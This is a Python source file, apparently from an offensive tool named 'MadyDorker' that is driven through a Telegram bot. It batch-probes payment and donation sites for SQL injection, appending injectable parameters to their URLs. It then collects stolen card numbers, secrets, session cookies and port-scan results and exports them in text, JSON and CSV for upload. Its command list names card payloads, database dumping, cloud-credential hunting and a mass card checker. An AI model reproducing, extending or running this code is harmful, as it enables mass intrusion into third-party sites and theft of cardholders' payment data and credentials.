                    _chunk_findings = []

                    for site in sub_batch:
                        domain = site['domain']
                        stored_url = site['url']

                        # ── Construct probe URLs (max 4 per site) ──
                        # Soft-target strategy: if the URL already has PHP/ASP
                        # params, use it directly. Otherwise try multiple
                        # injectable paths on the same origin.
                        probe_urls = []

                        # 1. Stored URL — always first (known reachable)
                        if '?' in stored_url and '=' in stored_url:
                            probe_urls.append(stored_url)
                        else:
                            # Append test param to make it injectable
                            probe_urls.append(stored_url + ("&" if "?" in stored_url else "?") + "id=1")

                        # 2. Extra probe paths on same origin (up to 3 more)
                        try:
                            _pu = urlparse(stored_url)
                            _origin = f"{_pu.scheme}://{_pu.netloc}"
                            # Pick probes based on URL pattern
                            _is_php_asp = '.php' in stored_url.lower() or '.asp' in stored_url.lower()
                            if _is_php_asp:
                                # Already a dynamic site — try a couple more PHP probes
                                _extra = [_origin + p for p in _PROBE_PATHS[:3]]
                            else:
                                # Generic site — try top injectable paths
                                _extra = [_origin + p for p in _PROBE_PATHS[:4]]
                            for ep in _extra:
                                if ep not in probe_urls and len(probe_urls) < 4:
                                    probe_urls.append(ep)
                        except Exception:
                            pass

                        # Create tasks — skip_precheck=True since these are
                        # known-reachable domains (discovered by payment discovery)
                        for _probe_url in probe_urls:
                            tasks.append(
                                self._process_url_safe(
                                    _probe_url, _chunk_results, _chunk_findings,
                                    skip_precheck=True,
                                )
                            )
                            _total_probes += 1

                    # Fire sub-batch in parallel
                    if tasks:
                        await asyncio.gather(*tasks, return_exceptions=True)

                    # Mark each site in sub-batch as scanned, detect findings per-domain
                    for site in sub_batch:
                        _dom = site['domain']
                        stored_url = site['url']

                        # Perform deep site scan for payment/donation sites
                        try:
                            deep_result = await self.deep_site_scanner.scan_site(stored_url)
                            if deep_result:
                                formatted_output = self.deep_site_scanner.format_result(deep_result)
                                logger.info(f"[DeepScan] {_dom}: {formatted_output}")
                        except Exception as e:
                            logger.debug(f"[DeepScan] Failed to scan {_dom}: {e}")

                        # Check for SQLi findings on this domain (from global tracker)
                        _has_sqli = any(
                            _dom in (v.get('url', '') or '')
                            for v in self.vulnerable_urls[_sqli_before:]
                        )
                        # Check for card findings on this domain
                        _has_cards = any(
                            _dom in str(c)
                            for c in self.found_cards[_cards_before:]
                        )
                        self.db.mark_payment_site_scanned(
                            _dom,
                            sqli_found=_has_sqli,
                            cards_found=_has_cards,
                        )

                    # Brief pause between sub-batches to avoid resource starvation
                    if self.running:
                        await asyncio.sleep(3)

                # ── Batch summary ──
                _new_sqli = len(self.vulnerable_urls) - _sqli_before
                _new_cards = len(self.found_cards) - _cards_before

                _summary = (
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"🎯💰 <b>Payment Scan Complete</b>\n\n"
                    f"<b>Sites scanned:</b> {len(unscanned)}\n"
                    f"<b>Probes sent:</b> {_total_probes}\n"
                    f"<b>New SQLi:</b> {_new_sqli}\n"
                    f"<b>New cards:</b> {_new_cards}\n"
                    f"<b>Next batch in:</b> {_interval // 60}m\n"
                    f"━━━━━━━━━━━━━━━━━━━━"
                )
                await self._send_progress(_summary)
                logger.info(
                    f"[PayScan] Batch done: {len(unscanned)} sites, "
                    f"{_total_probes} probes, {_new_sqli} SQLi, {_new_cards} cards"
                )

            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.error(f"[PayScan] Loop error: {e}", exc_info=True)

            await asyncio.sleep(_interval)

    async def _write_export(self) -> Optional[str]:
        """Write comprehensive exports in .txt, .json, and .csv formats."""
        self._export_counter += 1
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        base_path = os.path.join(self._export_dir, f"dorker_export_{ts}")

        stats = self.get_stats()

        # ════════════ TXT EXPORT ════════════
        lines = []
        lines.append("=" * 70)
        lines.append(f"  MadyDorker v{VERSION} — Export #{self._export_counter}")
        lines.append(f"  Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        lines.append(f"  Uptime: {stats.get('uptime', 'N/A')}")
        lines.append("=" * 70)
        lines.append("")

        # — Summary —
        lines.append("--- SUMMARY ---")
        lines.append(f"Cycles completed: {self.cycle_count}")
        lines.append(f"URLs scanned: {self.urls_scanned}")
        lines.append(f"Domains seen: {len(self.seen_domains)}")
        lines.append(f"SQLi vulns: {len(self.vulnerable_urls)}")
        lines.append(f"Secrets found: {len(self.found_secrets)}")
        lines.append(f"Gateways found: {len(self.found_gateways)}")
        lines.append(f"Cards found: {len(self.found_cards)}")
        lines.append(
            f"Cookies: {stats.get('cookies_total', 0)} (B3: {stats.get('b3_cookies', 0)})"
        )
        lines.append("")

        # — Vulnerable URLs (SQLi) —
        if self.vulnerable_urls:
            lines.append("--- VULNERABLE URLs (SQLi) ---")
            for v in self.vulnerable_urls:
                url = v.get("url", "N/A")
                param = v.get("param", v.get("parameter", "?"))
                technique = v.get("technique", v.get("type", "?"))
                dbms = v.get("dbms", "?")
                lines.append(f"  [{technique}/{dbms}] param={param}")
                lines.append(f"    {url}")
            lines.append("")

        # — Secrets —
        if self.found_secrets:
            lines.append("--- SECRETS ---")
            for s in self.found_secrets:
                stype = s.get("type", "unknown")
                value = s.get("value", "")
                source = s.get("url", s.get("source", "N/A"))
                lines.append(f"  [{stype}] {value}")
                lines.append(f"    Source: {source}")
            lines.append("")

        # — Gateways —
        if self.found_gateways:
            lines.append("--- GATEWAYS ---")
            for g in self.found_gateways:
                url = g.get("url", "N/A")
                gtype = g.get("type", g.get("gateway", "?"))
                lines.append(f"  [{gtype}] {url}")
            lines.append("")

        # — Cards —
        if self.found_cards:
            lines.append("--- CARDS ---")
            for c in self.found_cards:
                card = c if isinstance(c, str) else c.get("card", str(c))
                lines.append(f"  {card}")
            lines.append("")

        # — B3 Cookies —
        try:
            b3_cookies = self.db.get_b3_cookies()
            if b3_cookies:
                lines.append("--- B3 COOKIES ---")
                for bc in b3_cookies:
                    lines.append(f"  {bc.get('header_name', '?')}={bc.get('header_value', '?')}")
                    lines.append(f"    URL: {bc.get('url', '?')}")
                lines.append("")
        except Exception as e:
            logger.debug(f"building cookie report: {e}")

        # — ALL Cookies (grouped by domain) —
        try:
            all_cookies = self.db.get_all_cookies()
            if all_cookies:
                lines.append("--- ALL COOKIES ---")
                by_domain = {}
                for c in all_cookies:
                    dom = c.get("domain", "?")
                    if dom not in by_domain:
                        by_domain[dom] = []
                    by_domain[dom].append(c)
                for dom in sorted(by_domain.keys()):
                    lines.append(f"  [{dom}]")
                    for c in by_domain[dom]:
                        ctype = c.get("cookie_type", "")
                        tag = f" ({ctype})" if ctype else ""
                        lines.append(
                            f"    {c.get('cookie_name', '?')}={c.get('cookie_value', '?')}{tag}"
                        )
                    lines.append("")
                lines.append("")
        except Exception as e:
            logger.debug(f"building secrets report: {e}")

        # — All Scanned Domains —
        if self.seen_domains:
            lines.append("--- SCANNED DOMAINS ---")
            for d in sorted(self.seen_domains):
                lines.append(f"  {d}")
            lines.append("")

        # — Port Scan Results —
        try:
            port_scans = self.db.get_port_scans(limit=500)
            if port_scans:
                lines.append("--- PORT SCANS ---")
                by_domain = {}
                for ps in port_scans:
                    dom = ps.get("domain", "?")
                    if dom not in by_domain:
                        by_domain[dom] = []
                    by_domain[dom].append(ps)
                for dom, ports in sorted(by_domain.items()):
                    open_ports = [
                        f"{p.get('port', '?')}/{p.get('service', '?')}" for p in ports
                    ]
                    lines.append(f"  {dom}: {', '.join(open_ports)}")
                lines.append("")
        except Exception as e:
            logger.debug(f"building port scan report: {e}")

        lines.append("=" * 70)
        lines.append(f"  End of export — {len(lines)} lines")
        lines.append("=" * 70)

        txt_path = f"{base_path}.txt"
        json_path = f"{base_path}.json"
        csv_path = f"{base_path}.csv"
        exported_files = []

        try:
            # Write TXT
            with open(txt_path, "w") as f:
                f.write("\n".join(lines))
            exported_files.append(txt_path)

            # Write JSON — structured export of all findings
            import json as _json

            json_data = {
                "export_id": self._export_counter,
                "generated": datetime.now().isoformat(),
                "uptime": stats.get("uptime", ""),
                "summary": {
                    "cycles": self.cycle_count,
                    "urls_scanned": self.urls_scanned,
                    "domains_seen": len(self.seen_domains),
                    "sqli_vulns": len(self.vulnerable_urls),
                    "secrets_found": len(self.found_secrets),
                    "gateways_found": len(self.found_gateways),
                    "cards_found": len(self.found_cards),
                },
                "vulnerable_urls": self.vulnerable_urls[-500:],
                "gateways": self.found_gateways[-500:],
                "secrets": self.found_secrets[-500:],
                "cards": self.found_cards[-200:],
                "cookies": self.db.get_all_cookies() if hasattr(self, "db") else [],
                "b3_cookies": self.db.get_b3_cookies() if hasattr(self, "db") else [],
            }
            with open(json_path, "w") as f:
                _json.dump(json_data, f, indent=2, default=str)
            exported_files.append(json_path)

            # Write CSV — vulnerable URLs for easy import/sorting
            import csv as _csv

            with open(csv_path, "w", newline="") as f:
                writer = _csv.writer(f)
                writer.writerow(["type", "url", "detail", "dbms", "technique", "time"])
                for v in self.vulnerable_urls:
                    writer.writerow(
                        [
                            "sqli",
                            v.get("url", ""),
                            v.get("param", v.get("parameter", "")),
                            v.get("dbms", ""),
                            v.get("technique", v.get("type", "")),
                            v.get("time", v.get("found_at", "")),
                        ]
                    )
                for g in self.found_gateways:
                    writer.writerow(
                        [
                            "gateway",
                            g.get("url", ""),
                            g.get("type", ""),
                            "",
                            "",
                            g.get("time", ""),
                        ]
                    )
                for s in self.found_secrets:
                    writer.writerow(
                        [
                            "secret",
                            s.get("url", ""),
                            s.get("type", ""),
                            "",
                            s.get("value", ""),
                            s.get("time", ""),
                        ]
                    )
            exported_files.append(csv_path)

            logger.info(
                f"Export #{self._export_counter}: {len(exported_files)} files written ({len(lines)} txt lines)"
            )
            self._last_export_time = datetime.now()
            return txt_path  # Return primary txt path for Telegram upload
        except Exception as e:
            logger.error(f"Export write failed: {e}")
            return None

    def get_stats(self) -> Dict:
        """Get current statistics including DB stats."""
        uptime = ""
        if self.start_time:
            delta = datetime.now() - self.start_time
            hours = int(delta.total_seconds() // 3600)
            minutes = int((delta.total_seconds() % 3600) // 60)
            uptime = f"{hours}h {minutes}m"

        # Get DB stats
        db_stats = {}
        if hasattr(self, "db"):
            try:
                db_stats = self.db.get_stats()
            except Exception as e:
                logger.debug(f"getting DB stats: {e}")

        # Use DB counts (persisted) with in-memory as fallback
        gw_count = (
            self.db.get_gateway_count()
            if hasattr(self, "db")
            else len(self.found_gateways)
        )
        sec_count = (
            self.db.get_secret_count()
            if hasattr(self, "db")
            else len(self.found_secrets)
        )
        vuln_count = (
            self.db.get_vuln_count()
            if hasattr(self, "db")
            else len(self.vulnerable_urls)
        )
        card_count = (
            self.db.get_card_count() if hasattr(self, "db") else len(self.found_cards)
        )
        scan_count = db_stats.get("scans", self.urls_scanned)
        domain_count = db_stats.get("domains", len(self.seen_domains))

        return {
            "running": self.running,
            "uptime": uptime,
            "cycles": self.cycle_count,
            "urls_scanned": max(self.urls_scanned, scan_count),
            "seen_domains": max(len(self.seen_domains), domain_count),
            "gateways_found": gw_count,
            "secrets_found": sec_count,
            "sqli_vulns": vuln_count,
            "cards_found": card_count,
            "cookies_total": db_stats.get("cookies", 0),
            "b3_cookies": db_stats.get("b3_cookies", 0),
            "blocked_domains": len(self.db.get_blocked_domains())
            if hasattr(self, "db")
            else 0,
            "content_hashes": db_stats.get("content_hashes", 0),
            **self.reporter.get_stats(),
        }


# ==================== TELEGRAM BOT HANDLERS ====================
# CRITICAL FIX #7: Import command handlers and auth from pipeline.reporting
# Handler imports and bot setup moved to entry.py (Step 7).
# The bulk import below is deferred via __getattr__ so that
# `import main_v3` / `from main_v3 import MadyDorkerPipeline`
# does NOT trigger the circular chain:
#   main_v3 → pipeline.reporting → pipeline.orchestrator → main_v3
# Symbols are resolved lazily on first attribute access.

_REPORTING_IMPORTS: tuple = (
    # Auth/permission checks
    "_get_owner_id", "_is_owner", "_is_authorized", "_deny_access", "require_auth", "require_owner",
    # Rate limiting
    "check_rate_limit",
    # SSRF protection
    "_is_internal_url",
    # UI builders
    "_build_main_menu", "_build_stats_header", "menu_callback",
    # Command handlers (Phase 1)
    "cmd_start", "cmd_dorkon", "cmd_dorkoff", "cmd_status", "cmd_scan", "cmd_deepscan", "cmd_recon",
    "cmd_credcheck", "cmd_inject", "cmd_authscan", "cmd_mass", "cmd_stopscan",
    "cmd_cookies", "cmd_cookiehunt", "cmd_dorkstats", "cmd_sqlistats", "cmd_secrets", "cmd_dumps",
    "cmd_categories", "cmd_target", "cmd_firecrawl", "cmd_captcha", "cmd_proxy", "cmd_browser",
    "cmd_ecom", "cmd_crawlstats", "cmd_ports", "cmd_oob", "cmd_unionstats", "cmd_keys",
    "cmd_hotreload", "cmd_skip", "cmd_unblock", "cmd_stores", "cmd_del", "cmd_skvalidate", "cmd_checkkey",
    "cmd_dorkmode", "cmd_topdorks", "cmd_paydiscover", "cmd_paystop", "cmd_paystats",
    "cmd_register", "cmd_activate", "cmd_deactivate", "cmd_users", "cmd_myid",
    "cmd_ratelimit", "cmd_apifuzz", "cmd_report", "cmd_schedule", "cmd_panel", "cmd_export",
    "cmd_setgroup",
    # Command handlers (Phase 2: Advanced Scanners)
    "cmd_xss", "cmd_ssti", "cmd_lfi", "cmd_nosql", "cmd_graphql", "cmd_subs", "cmd_fuzz",
    # Command handlers (Phase 3: Additional Scanners)
    "cmd_cors", "cmd_crlf", "cmd_jwt", "cmd_redirect", "cmd_ssrf", "cmd_websocket",
    # Command handlers (Phase 4: Advanced Tools & AI)
    "cmd_nuclei", "cmd_dorkgen",
    # Command handlers (Phase 5: Intelligence & Reporting)
    "cmd_exportjson", "cmd_webhooks", "cmd_chains",
    # Command handlers (Phase 6: ML & Advanced Features)
    "cmd_mlfilter", "cmd_pluginmgr", "cmd_businesslogic",
    # Command handlers (Phase 7a: Data-Aware ML)
    "cmd_mlmodel", "cmd_datafilter", "cmd_datahunt",
    # Command handlers (Phase 7b: Payment API Security)
    "cmd_cardpayload", "cmd_apipayment", "cmd_paymentfuzzer", "cmd_gatewaytest", "cmd_webhook_enum", "cmd_idor_payment",
    # Command handlers (Phase 7c: Database & Cloud Discovery)
    "cmd_dbhunter", "cmd_cloudcreds", "cmd_s3enum", "cmd_dbdump", "cmd_metadata_enum", "cmd_snowflake_enum", "cmd_azure_storage_enum",
    "reg_callback",
    # Phase 8b: Mass bulk checker
    "cmd_masschk", "_handle_feed_upload",
    # Global state
    "scan_tasks",
    "_user_cmd_timestamps", "_RATE_LIMIT_SECONDS",
)


def _lazy_load_reporting():
    """Load all symbols from pipeline.reporting into this module's globals (once)."""
    import pipeline.reporting as _pr
    _g = globals()
    for _name in _REPORTING_IMPORTS:
        _g[_name] = getattr(_pr, _name)


def __getattr__(name: str):
    """Lazy-resolve pipeline.reporting symbols on first access."""
    if name in _REPORTING_IMPORTS:
        _lazy_load_reporting()
        return globals()[name]
    raise AttributeError(f"module {__name__!r} has no attribute {name!r}")


pipeline: Optional[MadyDorkerPipeline] = None
pipeline_task: Optional[asyncio.Task] = None


def get_pipeline(config: DorkerConfig = None) -> MadyDorkerPipeline:
    """Get or create the pipeline instance.

    NOTE: The canonical entry point is now entry.py.  This function
    remains so that internal callers (pipeline.reporting, tests) can
    still import it from main_v3 without changes.
    """
    global pipeline
    if pipeline is None:
        pipeline = MadyDorkerPipeline(config)
    return pipeline


# ════════════════════════════════════════════════════════════════════
# ENTRY POINT — delegates to entry.py
# ════════════════════════════════════════════════════════════════════

if __name__ == "__main__":
    from entry import main
    main()
